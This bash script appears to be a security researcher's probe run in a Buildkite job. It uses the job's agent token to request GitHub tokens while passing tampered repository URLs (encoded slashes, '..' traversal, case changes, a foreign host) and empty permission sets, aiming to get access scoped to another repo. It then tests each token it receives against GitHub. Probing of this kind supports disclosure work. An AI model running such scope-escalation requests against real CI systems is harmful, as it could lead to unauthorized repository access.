#!/usr/bin/env bash
# Hosted-agent-side probe #2: URL variants + empty/omitted permissions. Read-only GitHub GETs.
set -u
EP="${BUILDKITE_AGENT_ENDPOINT:-https://agent-edge.buildkite.com/v3}"
J="$BUILDKITE_JOB_ID"
T="$BUILDKITE_AGENT_ACCESS_TOKEN"
echo "RT-HOSTED2 job=$J agent=$BUILDKITE_AGENT_ID queue=$BUILDKITE_AGENT_META_DATA_QUEUE token_len=${#T}"
redact() { sed -E 's/("?(token|access_token)"?[[:space:]]*:[[:space:]]*")[^"]*"/\1<redacted>/g'; }
ghprobe() {
  local label="$1" tk="$2" gc
  [ -z "$tk" ] && { echo "GH[$label] no-token"; return; }
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/repos/ugbodagadave/bk-probe" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "GH[$label][bk-probe] http=$gc $(jq -c '{full_name,permissions}' /tmp/gh.body 2>/dev/null | head -c 200)"
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/repos/ugbodagadave/bk-probe-other" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "GH[$label][bk-probe-other] http=$gc $(jq -c '{full_name,permissions}' /tmp/gh.body 2>/dev/null | head -c 200)"
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/installation/repositories?per_page=100" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "GH[$label][install-repos] http=$gc $(jq -c '{total_count,repos:[.repositories[]?.full_name]}' /tmp/gh.body 2>/dev/null | head -c 300)"
}
mint() {
  local label="$1" path="$2" body="$3" code tk
  code=$(curl -sS -m 30 -o /tmp/rt.body -w '%{http_code}' -X POST "$EP$path" \
    -H "Authorization: Token $T" -H 'Accept: application/json' -H 'Content-Type: application/json' -H 'User-Agent: buildkite-agent/api' --data "$body")
  echo "== $label http=$code"
  redact < /tmp/rt.body | head -c 700; echo
  tk=$(jq -r '.token // empty' /tmp/rt.body 2>/dev/null)
  [ -n "$tk" ] && [ "$tk" != "null" ] && ghprobe "$label" "$tk"
}
echo "===== URL VARIANTS (all name the pipeline's own repo) ====="
mint G1-dotgit "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe.git","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G2-uppercase-owner "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/UGBODAGADAVE/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G3-encoded-slash-other "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave%2Fbk-probe-other","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G4-dotdot-other "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe/../bk-probe-other","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G5-http-scheme "/jobs/$J/github_workflow_access_token" '{"repo_url":"http://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G6-ghes-host "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://ghe.example/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G7-trailing-slash "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe/","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G8-query-param "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe?x=1","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== EMPTY / OMITTED PERMISSIONS ====="
mint F6-empty-perms "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{}}'
mint F7-no-perms-field "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml"}'
echo "===== DONE ====="
rm -f /tmp/rt.body /tmp/gh.body
